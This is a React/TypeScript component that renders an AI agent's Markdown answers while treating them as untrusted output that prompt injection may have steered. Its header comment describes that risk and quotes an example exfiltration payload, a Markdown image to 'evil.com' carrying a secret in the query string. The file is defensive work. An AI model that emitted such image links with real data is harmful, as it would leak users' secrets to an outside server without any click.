import ReactMarkdown, { type Components } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import { fileUrl, isImage } from './api'

// Renders the agent's answer as Markdown, safely.
//
// The answer is written by a model, and the model reads data and tool output
// that could contain hostile instructions ("prompt injection"). So we treat
// the answer as untrusted:
//
// - Raw HTML is NOT rendered. react-markdown shows it as text by default, and
//   we never add the rehype-raw plugin. So no <script>, no <iframe>.
// - react-markdown also drops dangerous link targets such as javascript:.
// - Images load ONLY from this conversation's own output files. Loading
//   ![](https://evil.com/?q=SECRET) would send data to another server without
//   anyone clicking anything, so any other image is shown as a plain link.

export default function Markdown({ text, conversationId }: { text: string; conversationId: string }) {
  const components: Components = {
    img: ({ src, alt }) => {
      const path = typeof src === 'string' ? src : ''
      const url = fileUrl(conversationId, path)
      if (url && isImage(path)) return <img src={url} alt={alt ?? ''} className="max-w-full rounded border" />
      return (
        <a href={url ?? path} target="_blank" rel="noreferrer">
          [image: {alt || 'untitled'}]
        </a>
      )
    },
    a: ({ href, children }) => {
      // A link to one of our files ("outputs/data.csv") becomes a download.
      const url = href ? fileUrl(conversationId, href) : null
      if (url) return <a href={url} download>{children}</a>
      // Other links open in a new tab, without telling the site where we came from.
      return (
        <a href={href} target="_blank" rel="noreferrer">
          {children}
        </a>
      )
    },
  }

  return (
    <div className="markdown">
      {/* remark-gfm adds GitHub's extras: tables, ~~strikethrough~~, task lists */}
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>
        {text}
      </ReactMarkdown>
    </div>
  )
}
